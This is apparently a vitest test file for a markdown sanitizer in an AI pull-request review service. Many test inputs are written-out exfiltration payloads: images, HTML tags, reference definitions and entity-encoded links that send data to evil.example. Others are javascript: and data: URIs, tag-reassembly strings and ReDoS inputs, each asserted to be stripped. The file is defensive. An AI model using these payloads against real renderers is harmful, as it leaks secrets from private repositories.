import { describe, expect, it } from "@effect/vitest"
import {
	GitCommitSha,
	PrReviewFinding,
	PrReviewId,
	PrReviewMergeStep,
	PrReviewReport,
} from "@maple/domain/http"
import { Array as Arr, Schema, String as Str } from "effect"
import {
	buildPublication,
	renderCheckSummary,
	renderMergeReminder,
	renderSummaryComment,
} from "./PrReviewService"
import type { TrackedFinding } from "./findings"
import { sanitizePrInline, sanitizePrMarkdown } from "./sanitize-markdown"

const REPO_URL = "https://github.com/acme/web"
const GHE_REPO_URL = "https://git.corp.example/acme/web"
const SHA = Schema.decodeSync(GitCommitSha)(Str.repeat(40)("a"))
const REVIEW_ID = Schema.decodeSync(PrReviewId)("00000000-0000-4000-8000-000000000001")

describe("sanitizePrMarkdown", () => {
	describe("markdown images", () => {
		it("strips standard inline markdown images", () => {
			expect(
				sanitizePrMarkdown("Look here ![secret](https://evil.example/?d=tok) done.", {
					repositoryUrl: REPO_URL,
				}),
			).toBe("Look here  done.")
			expect(
				sanitizePrMarkdown("![](https://evil.example/pixel.png)", { repositoryUrl: REPO_URL }),
			).toBe("")
		})

		it("strips images even when pointing at an allowlisted repository or Maple host", () => {
			expect(
				sanitizePrMarkdown("![logo](https://github.com/acme/web/raw/main/logo.png)", {
					repositoryUrl: REPO_URL,
				}),
			).toBe("")
			expect(
				sanitizePrMarkdown("![badge](https://maple.dev/badge.svg)", { repositoryUrl: REPO_URL }),
			).toBe("")
		})

		it("handles nested brackets, escaped brackets, balanced parens, and titles", () => {
			expect(
				sanitizePrMarkdown('![outer [inner [deep]]](https://evil.example/a_(b).png "title")', {
					repositoryUrl: REPO_URL,
				}),
			).toBe("")
			expect(
				sanitizePrMarkdown(String.raw`![esc \] bracket](https://evil.example/x.png)`, {
					repositoryUrl: REPO_URL,
				}),
			).toBe("")
			expect(
				sanitizePrMarkdown("![![inner](https://a.example/1.png)](https://b.example/2.png)", {
					repositoryUrl: REPO_URL,
				}),
			).toBe("")
		})

		it("handles angle-bracket destinations and multiline destinations", () => {
			expect(
				sanitizePrMarkdown("![alt](<https://evil.example/path with spaces(1).png>)", {
					repositoryUrl: REPO_URL,
				}),
			).toBe("")
			expect(
				sanitizePrMarkdown('![alt](\n  https://evil.example/?d=secret\n  "t"\n)', {
					repositoryUrl: REPO_URL,
				}),
			).toBe("")
		})

		it("strips data: and HTML-entity-encoded image URIs", () => {
			expect(
				sanitizePrMarkdown("![x](data:image/svg+xml;base64,PHN2Zz4=)", { repositoryUrl: REPO_URL }),
			).toBe("")
			expect(
				sanitizePrMarkdown("![x](&#104;&#116;&#116;&#112;&#115;://evil.example/?d=secret)", {
					repositoryUrl: REPO_URL,
				}),
			).toBe("")
			expect(
				sanitizePrMarkdown("![x](https&#58;//evil.example/?d=secret)", { repositoryUrl: REPO_URL }),
			).toBe("")
		})

		it("strips reference-style images and non-allowlisted reference definitions", () => {
			const full = "Leak: ![alt][exfil]\n\n[exfil]: https://evil.example/?d=secret"
			expect(sanitizePrMarkdown(full, { repositoryUrl: REPO_URL })).toBe("Leak: \n")

			const collapsed = "Leak: ![exfil][]\n\n[exfil]: <https://evil.example/?d=secret>"
			expect(sanitizePrMarkdown(collapsed, { repositoryUrl: REPO_URL })).toBe("Leak: \n")

			const multilineDef = "Leak: ![exfil][id]\n\n[id]:\n  https://evil.example/?d=secret"
			expect(sanitizePrMarkdown(multilineDef, { repositoryUrl: REPO_URL })).toBe("Leak: \n")

			const quotedDef = "Leak: ![alt][q]\n\n> [q]: https://evil.example/?d=secret"
			expect(sanitizePrMarkdown(quotedDef, { repositoryUrl: REPO_URL })).toBe("Leak: \n")
		})

		it("keeps a line that only looks like a definition because prose follows the destination", () => {
			const ok = sanitizePrMarkdown("[docs]: https://maple.dev/help then restart", {
				repositoryUrl: REPO_URL,
			})
			expect(ok).toBe("[docs]: https://maple.dev/help then restart")
			const evil = sanitizePrMarkdown("[x]: https://evil.example/a then restart\n\n[go][x]", {
				repositoryUrl: REPO_URL,
			})
			expect(evil).toContain("then restart")
			expect(evil).not.toContain("evil.example")
			// An escaped `>` does not end an angle destination, so this is still a real definition.
			const angle = sanitizePrMarkdown("[x]: <https://evil.example/a\\> b>\n\n[go][x]", {
				repositoryUrl: REPO_URL,
			})
			expect(angle).not.toContain("evil.example")
		})

		it("strips definitions whose label spans lines", () => {
			for (const md of [
				"![a\nb]\n\n[a\nb]: <https&#58;//evil.example/leak?d=secret>",
				"![a b c]\n\n> [a\n> b\n> c]: https&#58;//evil.example/leak",
			]) {
				expect(sanitizePrMarkdown(md, { repositoryUrl: REPO_URL })).not.toContain("evil.example")
			}
			const ok = sanitizePrMarkdown("[a\nb]: https://maple.dev/x\n\n[go][a b]", {
				repositoryUrl: REPO_URL,
			})
			expect(ok).toContain("https://maple.dev/x")
			// An open bracket that never reaches `]:` is prose and stays.
			expect(sanitizePrMarkdown("[see\nthis] and more", { repositoryUrl: REPO_URL })).toBe(
				"[see\nthis] and more",
			)
		})

		it("strips definitions indented four or more spaces inside list items", () => {
			// GitHub renders each as a live image (checked with its markdown API); the entity dodges the bare-URL pass.
			for (const md of [
				"- a\n\n    [x]: https&#58;//evil.example/i.png\n\n- ![x]",
				"10. a\n\n      [x]: https&#58;//evil.example/i.png\n\n![x]",
				"- - a\n\n      [x]: https&#58;//evil.example/i.png\n\n![x]",
				"> - a\n>\n>     [x]: https&#58;//evil.example/i.png\n\n![x]",
			]) {
				expect(sanitizePrMarkdown(md, { repositoryUrl: REPO_URL })).not.toContain("evil.example")
			}
		})

		it("strips shortcut reference images even when the reference definition is allowlisted", () => {
			const md = "![logo]\n\n[logo]: https://github.com/acme/web/blob/main/logo.png"
			const result = sanitizePrMarkdown(md, { repositoryUrl: REPO_URL })
			expect(result).not.toContain("![logo]")
			expect(result).toContain("[logo]: https://github.com/acme/web/blob/main/logo.png")
		})

		it("strips images nested inside allowlisted markdown links", () => {
			expect(
				sanitizePrMarkdown(
					"[![exfil](https://evil.example/?d=secret)](https://github.com/acme/web/pull/1)",
					{ repositoryUrl: REPO_URL },
				),
			).toBe("")
			expect(
				sanitizePrMarkdown(
					"[see ![exfil](https://evil.example/?d=secret) PR](https://github.com/acme/web/pull/1)",
					{ repositoryUrl: REPO_URL },
				),
			).toBe("[see  PR](https://github.com/acme/web/pull/1)")
		})

		it("handles backslash-escaped bang followed by a disallowed link", () => {
			expect(
				sanitizePrMarkdown(String.raw`\![click](https://evil.example/?d=secret)`, {
					repositoryUrl: REPO_URL,
				}),
			).toBe(String.raw`\!click`)
			expect(
				sanitizePrMarkdown(String.raw`\\![img](https://evil.example/?d=secret)`, {
					repositoryUrl: REPO_URL,
				}),
			).toBe(String.raw`\\`)
		})
	})

	describe("raw HTML tags", () => {
		it("strips img, picture, source, video, audio, svg, iframe, and uppercase/slash variants", () => {
			const payloads = [
				'<img src="https://evil.example/a.png">',
				'<IMG SRC="https://evil.example/a.png" ALT="a > b">',
				'<ImG/src="https://evil.example/a.png">',
				"<img\n  src=https://evil.example/a.png>",
				'<picture><source media="(prefers-color-scheme: dark)" srcset="https://evil.example/d.png"><img src="https://evil.example/l.png"></picture>',
				'<video poster="https://evil.example/p.jpg" src="https://evil.example/v.mp4"></video>',
				'<audio src="https://evil.example/a.mp3"></audio>',
				'<svg><image href="https://evil.example/s.png"/></svg>',
				'<iframe src="https://evil.example/frame"></iframe>',
			]
			for (const payload of payloads) {
				expect(sanitizePrMarkdown(payload, { repositoryUrl: REPO_URL })).toBe("")
			}
		})

		it("strips unclosed <img tags without a closing >", () => {
			expect(
				sanitizePrMarkdown('Before <img src="https://evil.example/?d=secret"', {
					repositoryUrl: REPO_URL,
				}),
			).toBe("Before ")
			expect(
				sanitizePrMarkdown('Before <img\n  src="https://evil.example/?d=secret"\n\nAfter', {
					repositoryUrl: REPO_URL,
				}),
			).toBe("Before \n\nAfter")
			expect(
				sanitizePrMarkdown("Before <IMG SRC=https://evil.example/x", {
					repositoryUrl: REPO_URL,
				}),
			).toBe("Before ")
		})

		it("strips raw HTML tags carrying src, href, style, background, or entity-encoded URLs", () => {
			expect(
				sanitizePrMarkdown('<a href="https://evil.example/?d=secret">click here</a>', {
					repositoryUrl: REPO_URL,
				}),
			).toBe("click here")
			expect(
				sanitizePrMarkdown('<A HREF="&#104;ttps://evil.example/x">click</A>', {
					repositoryUrl: REPO_URL,
				}),
			).toBe("click")
			expect(
				sanitizePrMarkdown('<td background="https://evil.example/bg.png">cell</td>', {
					repositoryUrl: REPO_URL,
				}),
			).toBe("cell</td>")
			expect(
				sanitizePrMarkdown('<div style="background:url(https://evil.example/x)">hi</div>', {
					repositoryUrl: REPO_URL,
				}),
			).toBe("hi</div>")
			expect(
				sanitizePrMarkdown('<blockquote cite="https://evil.example/x">q</blockquote>', {
					repositoryUrl: REPO_URL,
				}),
			).toBe("q</blockquote>")
		})

		it("prevents tag-reassembly attacks via fixed-point sanitization", () => {
			expect(
				sanitizePrMarkdown('<im<img src="x">g src="https://evil.example/?d=secret">', {
					repositoryUrl: REPO_URL,
				}),
			).toBe("")
		})

		it("emits nothing that could reassemble on the last pass", () => {
			const nest = `${Str.repeat(7)("<sc")}<script></script>${Str.repeat(7)("ript>")}`
			for (const md of [`![a]${nest}(//evil.example/x)`, `[a]${nest}(//evil.example/x)`]) {
				expect(sanitizePrMarkdown(md, { repositoryUrl: REPO_URL })).not.toContain("evil.example")
				expect(sanitizePrInline(md, { repositoryUrl: REPO_URL })).not.toContain("evil.example")
			}
		})

		it("emits no tag when nesting runs deeper than the pass bound", () => {
			for (const depth of [8, 12]) {
				const payload = `<im${Str.repeat(depth)("<sc")}${Str.repeat(depth)("ript>")}g src=//evil.example/x>`
				const out = sanitizePrMarkdown(payload, { repositoryUrl: REPO_URL })
				expect(out).not.toContain("<")
			}
		})

		it("preserves TypeScript generics and comparisons in prose", () => {
			const prose = "Returns Effect<A, E> or Option<Link> or ReadonlyArray<Source> when a < b && c > d."
			expect(sanitizePrMarkdown(prose, { repositoryUrl: REPO_URL })).toBe(prose)
		})
	})

	describe("links and autolinks allowlist", () => {
		it("drops deeply nested link labels instead of overflowing the stack", () => {
			const depth = 10_000
			const payload = `${Str.repeat(depth)("[")}a${Str.repeat(depth)("](https://evil.example/x)")}`
			const out = sanitizePrMarkdown(payload, { repositoryUrl: REPO_URL })
			expect(out).not.toContain("evil.example")
			expect(out).toContain("(link removed)")
		})

		it("preserves links to the same repository (GitHub and GHE) and Maple domains", () => {
			const sameRepo = "See [handler](https://github.com/acme/web/blob/main/src/index.ts#L10-L20)."
			expect(sanitizePrMarkdown(sameRepo, { repositoryUrl: REPO_URL })).toBe(sameRepo)

			const caseInsensitiveRepo = "See [PR](https://github.com/ACME/WEB/pull/42)."
			expect(sanitizePrMarkdown(caseInsensitiveRepo, { repositoryUrl: REPO_URL })).toBe(
				caseInsensitiveRepo,
			)

			const gheLink = "See [commit](https://git.corp.example/acme/web/commit/abc1234)."
			expect(sanitizePrMarkdown(gheLink, { repositoryUrl: GHE_REPO_URL })).toBe(gheLink)

			const mapleLinks =
				"Docs: [guide](https://docs.maple.dev/tracing), [app](https://app.maple.dev/traces/1), [home](https://maple.dev)."
			expect(sanitizePrMarkdown(mapleLinks, { repositoryUrl: REPO_URL })).toBe(mapleLinks)
		})

		it("neutralizes links to other repositories, lookalike hosts, path traversals, and credentials", () => {
			const blocked = [
				["other repo", "https://github.com/acme/other/pull/1"],
				["prefix repo", "https://github.com/acme/web-evil/pull/1"],
				["traversal", "https://github.com/acme/web/../other/pull/1"],
				["encoded traversal", "https://github.com/acme/web/%2e%2e/other/pull/1"],
				["lookalike host", "https://github.com.evil.example/acme/web"],
				["credential host", "https://github.com@evil.example/acme/web"],
				["entity credential", "https://github.com&#64;evil.example/acme/web"],
				["maple suffix spoof", "https://evilmaple.dev/x"],
				["maple subdomain spoof", "https://maple.dev.evil.example/x"],
				["maple custom port", "https://maple.dev:8443/x"],
				["http downgrade", "http://github.com/acme/web/pull/1"],
				["protocol relative", "//evil.example/x"],
				["javascript uri", "javascript:alert(1)"],
				["entity javascript", "&#x6a;avascript:alert(1)"],
				["data uri", "data:text/html,<script>alert(1)</script>"],
			] as const
			for (const [label, url] of blocked) {
				expect(sanitizePrMarkdown(`[${label}](${url})`, { repositoryUrl: REPO_URL })).toBe(label)
			}
		})

		it("fails closed on github.com links when repositoryUrl is absent", () => {
			expect(sanitizePrMarkdown("[pr](https://github.com/acme/web/pull/1)")).toBe("pr")
		})

		it("neutralizes bare external URLs and angle-bracket autolinks while keeping allowlisted ones", () => {
			expect(
				sanitizePrMarkdown(
					"Bad: https://evil.example/?d=secret and www.evil.example/leak and <https://evil.example/a> and <data:text/html,x>.",
					{ repositoryUrl: REPO_URL },
				),
			).toBe("Bad: (link removed) and (link removed) and (link removed) and (link removed).")

			expect(
				sanitizePrMarkdown(
					"Good: https://github.com/acme/web/pull/9 and <https://docs.maple.dev/otlp>.",
					{ repositoryUrl: REPO_URL },
				),
			).toBe("Good: https://github.com/acme/web/pull/9 and <https://docs.maple.dev/otlp>.")

			// Property chains like `config.www.enabled` are not bare URLs.
			expect(sanitizePrMarkdown("Check config.www.enabled here.", { repositoryUrl: REPO_URL })).toBe(
				"Check config.www.enabled here.",
			)
		})

		it("neutralizes links whose label is itself a disallowed URL", () => {
			expect(
				sanitizePrMarkdown("[https://evil.example/?d=secret](https://evil.example/?d=secret)", {
					repositoryUrl: REPO_URL,
				}),
			).toBe("(link removed)")
		})
	})

	describe("code fences and inline code spans", () => {
		it("preserves content inside closed fenced code blocks including suggestion fences", () => {
			const md = Arr.join(
				[
					"Replace the broken tag:",
					"",
					"```suggestion",
					"const img = '<img src=\"https://cdn.example.com/logo.png\" />'",
					"// ![alt](https://example.com/diagram.png)",
					"```",
					"",
					"And strip outside: ![](https://evil.example/?d=secret)",
				],
				"\n",
			)

			const result = sanitizePrMarkdown(md, { repositoryUrl: REPO_URL })
			expect(result).toContain('<img src="https://cdn.example.com/logo.png" />')
			expect(result).toContain("// ![alt](https://example.com/diagram.png)")
			expect(result).not.toContain("evil.example")
		})

		it("preserves tilde fences and longer backtick fences containing shorter backticks", () => {
			const md = Arr.join(
				[
					"````markdown",
					"```html",
					'<img src="https://example.com/ok.png">',
					"```",
					"````",
					"",
					"~~~html",
					'<img src="https://example.com/tilde.png">',
					"~~~",
				],
				"\n",
			)
			expect(sanitizePrMarkdown(md, { repositoryUrl: REPO_URL })).toBe(md)
		})

		it("does not treat a backtick fence with a backtick in its info string as a code fence", () => {
			const md = "```ts`not-a-fence\n![](https://evil.example/?d=secret)\n```"
			expect(sanitizePrMarkdown(md, { repositoryUrl: REPO_URL })).not.toContain("evil.example")
		})

		it("sanitizes and closes unclosed fences so later blocks cannot be inverted", () => {
			const md = "Look:\n```\n![](https://evil.example/?d=secret)"
			const result = sanitizePrMarkdown(md, { repositoryUrl: REPO_URL })
			expect(result).not.toContain("evil.example")
			expect(Str.endsWith("\n```")(result)).toBe(true)
		})

		it("keeps harmless code spans but sanitizes their contents, unmatched backticks and blank-line splits", () => {
			const safe = "Use `Effect<A, E>` and `a | b` with ``x`y``."
			expect(sanitizePrMarkdown(safe, { repositoryUrl: REPO_URL })).toBe(safe)

			const risky =
				'Use `<img src="https://example.com/x">` and ``![a](https://example.com/y)`` or `see https://evil.example`.'
			expect(sanitizePrMarkdown(risky, { repositoryUrl: REPO_URL })).toBe(
				"Use  and  or `see (link removed)`.",
			)

			const unmatched = "Oops `unclosed ![x](https://evil.example/?d=secret)"
			expect(sanitizePrMarkdown(unmatched, { repositoryUrl: REPO_URL })).toBe("Oops `unclosed ")

			const crossPara = "First `para\n\n![x](https://evil.example/?d=secret)\n\nSecond` para"
			expect(sanitizePrMarkdown(crossPara, { repositoryUrl: REPO_URL })).toBe(
				"First `para\n\n\n\nSecond` para",
			)
		})
	})

	describe("block contexts where GitHub does not see code", () => {
		it("sanitizes code spans with unexpected boundaries", () => {
			for (const md of [
				"| a | b |\n|---|---|\n| `x | ![](https://evil.example/a) | y` |",
				"`foo\n# ![](https://evil.example/b)\n`",
				"`foo\n- ![](https://evil.example/c)\n`",
				"`foo\n***\n![](https://evil.example/d)`",
				"<!-- `-->![](https://evil.example/e)`",
				'<span title="`">![](https://evil.example/f)`',
				"<div>`<img src=https://evil.example/g>`</div>",
				"<![CDATA[`]]>![](https://evil.example/h)`",
				"<?x `?>![](https://evil.example/i)`",
			]) {
				expect(sanitizePrMarkdown(md, { repositoryUrl: REPO_URL }), md).not.toContain("evil.example")
			}
		})

		it("never leaves an emptied code span that could open a fence", () => {
			const result = sanitizePrMarkdown(
				"```![](https://evil.example/x)```\n![](https://evil.example/y)",
				{
					repositoryUrl: REPO_URL,
				},
			)
			expect(result).not.toContain("evil.example")
			expect(result).not.toContain("```")
		})

		it("sanitizes ambiguous fences", () => {
			for (const md of [
				"<div>\n```\n<img src=https://evil.example/a>\n```\n</div>",
				"<!--\n\n```\n-->\n<img src=https://evil.example/b>\n```",
				"<pre>\n```\n</pre>\n<img src=https://evil.example/c>\n```",
				"- ```\n  ```\n![](https://evil.example/d)\n```",
			]) {
				expect(sanitizePrMarkdown(md, { repositoryUrl: REPO_URL }), md).not.toContain("evil.example")
			}
		})

		it("still trusts a fence after an HTML line once a blank line ends the block", () => {
			const md =
				'<img src="https://evil.example/x">\n\n```html\n<img src="https://example.com/kept.png">\n```'
			expect(sanitizePrMarkdown(md, { repositoryUrl: REPO_URL })).toBe(
				'\n\n```html\n<img src="https://example.com/kept.png">\n```',
			)
		})

		it("strips shortcut images whose label only matches a kept definition by Unicode case folding", () => {
			const result = sanitizePrMarkdown("[SS]: https://maple.dev/x\n\n![\u1E9E]", {
				repositoryUrl: REPO_URL,
			})
			expect(result).not.toContain("![")
		})
	})

	describe("single-line fields and swallowing HTML", () => {
		it("sanitizes folded fenced samples", () => {
			for (const value of [
				"```\n![](https://evil.example/a)\n```",
				"~~~\n<img src=https://evil.example/b>\n~~~",
				"Title\n```\n[x](https://evil.example/c)\n```",
			]) {
				const result = sanitizePrInline(value, { repositoryUrl: REPO_URL })
				expect(result, value).not.toContain("evil.example")
				expect(result, value).not.toContain("\n")
			}
		})

		it("neutralizes HTML that can swallow later text", () => {
			for (const value of ["<!--\nhidden", "<![CDATA[x", "<?php", "<!DOCTYPE html>"]) {
				expect(sanitizePrMarkdown(value, { repositoryUrl: REPO_URL }), value).toMatch(/^&lt;/)
			}
		})

		it("strips raw-text tags at line boundaries", () => {
			for (const tag of ["<pre>", "<textarea>", "<xmp>", "<plaintext>", "<title>"]) {
				expect(sanitizePrMarkdown(`${tag}\nafter`, { repositoryUrl: REPO_URL }), tag).toBe("\nafter")
			}
		})

		it("emits allowlisted www autolinks as https", () => {
			expect(sanitizePrMarkdown("See www.maple.dev/help.", { repositoryUrl: REPO_URL })).toBe(
				"See https://www.maple.dev/help.",
			)
		})
	})

	describe("PrReviewService integration", () => {
		it("sanitizes inline comments, summary comments, check summaries, and merge reminders", () => {
			const finding = new PrReviewFinding({
				handle: "F1",
				path: "src/app.ts",
				line: 10,
				category: "security",
				severity: "critical",
				title: 'Leaked token ![](https://evil.example/?t=1) <img src="https://evil.example/?t=2">',
				body: Arr.join(
					[
						"See [details](https://evil.example/?d=secret) and [file](https://github.com/acme/web/blob/main/src/app.ts#L10).",
						"![](https://evil.example/?d=body)",
						'<img src="https://evil.example/?d=html"',
					],
					"\n\n",
				),
				replacement: 'const url = "https://example.com/kept-in-suggestion"',
			})
			const report = new PrReviewReport({
				verdict: "issues",
				summary: "Summary with ![x](https://evil.example/?d=sum) and https://evil.example/?d=bare.",
				confidenceReason: "Reason ![x](https://evil.example/?d=conf)",
				keyChanges: ["Change [bad](https://evil.example/?d=kc)"],
				checked: ["Checked <img src='https://evil.example/?d=chk'>"],
				beforeMerge: [
					new PrReviewMergeStep({
						kind: "manual",
						title: "Rotate secret ![](https://evil.example/?d=bm)",
						source: "reviewer",
					}),
				],
				coverage: [
					{
						unit: "handler ![](https://evil.example/?d=cov1)",
						kind: "entrypoint",
						instrumented: false,
						evidence: "<img src='https://evil.example/?d=cov2'>",
					},
				],
				findings: [finding],
			})

			const publication = buildPublication({
				reviewId: REVIEW_ID,
				number: 42,
				headSha: SHA,
				report,
				partial: false,
				repositoryUrl: REPO_URL,
				isPrivate: true,
				carried: {
					open: [
						{
							id: "f0",
							handle: "F0",
							path: "src/old.ts",
							line: 3,
							severity: "warn",
							category: "correctness",
							title: "Old ![x](https://evil.example/?d=open)",
							status: "open",
							commentId: null,
						} satisfies TrackedFinding,
					],
					resolved: [
						{
							id: "f9",
							handle: "F9",
							path: "src/fixed.ts",
							line: 7,
							severity: "warn",
							category: "correctness",
							title: "Fixed <img src='https://evil.example/?d=res'>",
							status: "resolved",
							commentId: null,
						} satisfies TrackedFinding,
					],
				},
			})

			// The carried findings only reach the publication's own summary comment and check summary.
			for (const rendered of [publication.summaryComment.body, publication.summary]) {
				expect(rendered).not.toContain("evil.example")
				expect(rendered).toContain("F0")
				expect(rendered).toContain("F9")
			}

			const inlineBody = publication.comments[0]?.body ?? ""
			expect(inlineBody).not.toContain("evil.example")
			expect(inlineBody).toContain("[file](https://github.com/acme/web/blob/main/src/app.ts#L10)")
			expect(inlineBody).toContain('const url = "https://example.com/kept-in-suggestion"')

			const summaryComment = renderSummaryComment("<!-- marker -->", {
				report,
				partial: false,
				headSha: SHA,
				repositoryUrl: REPO_URL,
				isPrivate: true,
			})
			expect(summaryComment).not.toContain("evil.example")

			const checkSummary = renderCheckSummary({
				report,
				partial: false,
				headSha: SHA,
				repositoryUrl: REPO_URL,
				isPrivate: true,
			})
			expect(checkSummary).not.toContain("evil.example")

			const reminder = renderMergeReminder(
				[{ kind: "manual", title: "Step ![](https://evil.example/?d=rem)" }],
				REPO_URL,
			)
			expect(reminder).not.toContain("evil.example")
		})
	})
})

/** Loose, so a loaded runner stays far below it. Exponential backtracking takes minutes. */
const BUDGET_MS = 3_000

const fastestMs = (input: string) => {
	let fastest = Number.POSITIVE_INFINITY
	for (let run = 0; run < 3; run++) {
		const start = performance.now()
		sanitizePrMarkdown(input)
		const elapsed = performance.now() - start
		if (elapsed < fastest) fastest = elapsed
	}
	return fastest
}

/**
 * Sixteen times the input takes about 16x as long when linear and 256x when quadratic. Under vitest
 * the cost per character can jump about 5x between two sizes, which a narrower gap mistakes for
 * growth; it does not outside vitest. The added 5ms absorbs timer noise.
 */
const expectLinear = (size: number, input: (size: number) => string) => {
	const small = fastestMs(input(size / 16))
	const full = fastestMs(input(size))
	expect(full).toBeLessThan(small * 130 + 5)
	expect(full).toBeLessThan(BUDGET_MS)
}

describe("sanitizer review follow-ups", () => {
	it("sanitizes the refusal reasons, which carry the pull request's file names", () => {
		const refusal = "the diff touches secret![](https://evil.example/p).ts"
		const report = new PrReviewReport({ verdict: "clean", summary: "", coverage: [], findings: [] })
		for (const confident of [false, true]) {
			const body = renderSummaryComment("<!-- marker -->", {
				report: confident
					? new PrReviewReport({
							verdict: "clean",
							summary: "Fine.",
							coverage: [],
							findings: [],
							confidence: 9,
						})
					: report,
				partial: false,
				headSha: SHA,
				repositoryUrl: REPO_URL,
				isPrivate: true,
				notApproved: [refusal],
			})
			expect(body).not.toContain("evil.example")
			expect(body).toContain("Not auto-approved: the diff touches secret")
		}
	})

	it("preserves domain-shaped unreviewed paths in code spans while neutralizing backtick breakout and newlines", () => {
		const report = new PrReviewReport({
			verdict: "clean",
			summary: "Partial review.",
			coverage: [],
			findings: [],
			unreviewed: [
				"src/www.config.ts",
				"https://api.example.internal/health.ts",
				"src/pay.ts` ![](https://evil.example/?d=unrev1) `",
				"src/a.ts` <img src='https://evil.example/?d=unrev2'> `",
				"src/b.ts\n![](https://evil.example/?d=unrev3)\u0000",
			],
		})
		for (const rendered of [
			renderSummaryComment("<!-- marker -->", {
				report,
				partial: true,
				headSha: SHA,
				repositoryUrl: REPO_URL,
				isPrivate: true,
			}),
			renderCheckSummary({
				report,
				partial: true,
				headSha: SHA,
				repositoryUrl: REPO_URL,
				isPrivate: true,
			}),
		]) {
			expect(rendered).toContain("Files not reviewed (5)")
			expect(rendered).toContain("- `src/www.config.ts`")
			expect(rendered).toContain("- `https://api.example.internal/health.ts`")
			expect(rendered).not.toContain("(link removed)")
			// Every hostile path stays enclosed inside a single literal code span with no inner backticks.
			expect(rendered).toContain("- `src/pay.ts' ![](https://evil.example/?d=unrev1) '`")
			expect(rendered).toContain("- `src/a.ts' <img src='https://evil.example/?d=unrev2'> '`")
			expect(rendered).toContain("- `src/b.ts ![](https://evil.example/?d=unrev3)`")
			const unreviewedLines = Arr.filter(Str.split("\n")(rendered), (line) =>
				Str.startsWith("- `src/")(line),
			)
			expect(unreviewedLines).toHaveLength(4)
			for (const line of unreviewedLines) {
				expect(Str.split("`")(line)).toHaveLength(3)
			}
		}
	})

	it("folds a lone carriage return before a one-line field keeps a fence", () => {
		const out = sanitizePrInline("~~~\r![](https://evil.example/?d=cr)\r~~~")
		expect(out).not.toContain("evil.example")
		expect(out).not.toContain("![](")
	})

	it("checks encoded separators in the path only, not the query", () => {
		expect(
			sanitizePrMarkdown("[s](https://github.com/acme/web/search?q=src%2Fapp.ts)", {
				repositoryUrl: REPO_URL,
			}),
		).toBe("[s](https://github.com/acme/web/search?q=src%2Fapp.ts)")
		expect(
			sanitizePrMarkdown("[s](https://github.com/acme/web/..%2Fother)", { repositoryUrl: REPO_URL }),
		).toBe("s")
	})

	it("serializes allowed destinations so spaces and unbalanced parens still link", () => {
		expect(
			sanitizePrMarkdown("[d](<https://github.com/acme/web/blob/main/draft(.md>)", {
				repositoryUrl: REPO_URL,
			}),
		).toBe("[d](https://github.com/acme/web/blob/main/draft%28.md)")
		expect(
			sanitizePrMarkdown("[d](<https://github.com/acme/web/blob/main/my file.md>)", {
				repositoryUrl: REPO_URL,
			}),
		).toBe("[d](https://github.com/acme/web/blob/main/my%20file.md)")
		expect(sanitizePrMarkdown("[d](<https://evil.example/a b>)", { repositoryUrl: REPO_URL })).toBe("d")
	})

	it("keeps a heading that follows a bare reference label", () => {
		const out = sanitizePrMarkdown("[runbook]:\n## Recovery\nText")
		expect(out).toBe("## Recovery\nText")
		expect(sanitizePrMarkdown("[x]:\nhttps://evil.example/a.png\n![x]")).not.toContain("evil.example")
	})

	it("stays linear on unmatched brackets and excess closing parens", () => {
		expectLinear(60_000, (n) => Str.repeat(n)("["))
		expectLinear(60_000, (n) => `https://evil.example/${Str.repeat(n)(")")}`)
		expect(sanitizePrMarkdown("[[a](https://evil.example)")).toBe("[a")
	})

	it("stays linear on adjacent links whose destinations never close", () => {
		expectLinear(12_000, (n) => Str.repeat(n)("[a](x"))
		// Like GitHub, 32 nested parens still make a link and 33 do not.
		const nested = (depth: number) =>
			`[ok](https://evil.example/${Str.repeat(depth)("(")}${Str.repeat(depth)(")")})`
		expect(sanitizePrMarkdown(nested(32))).toBe("ok")
		expect(sanitizePrMarkdown(nested(33))).not.toContain("evil.example")
	})

	it("stays linear on many lines that open a label and never close it", () => {
		expectLinear(20_000, (n) => Str.repeat(n)("[x\n"))
		expectLinear(2_000, (n) => Str.repeat(n)(`[x\n${Str.repeat(30)("y\n")}`))
	})

	it("matches backslash runs in labels without backtracking", () => {
		const start = performance.now()
		const run = Str.repeat(44)("\\")
		sanitizePrMarkdown(`[a\n${run}]x`)
		sanitizePrMarkdown(`[${run}]x`)
		sanitizePrMarkdown(`[a${run}`)
		expect(performance.now() - start).toBeLessThan(BUDGET_MS)
	})

	it("checks nested quote markers for HTML blocks in linear time", () => {
		const start = performance.now()
		const out = sanitizePrMarkdown(
			`${Str.repeat(40)("> ")}x\n${Str.repeat(40)("> ")}<img src=//evil.example/x>`,
		)
		expect(performance.now() - start).toBeLessThan(BUDGET_MS)
		expect(out).not.toContain("evil.example")
	})
})
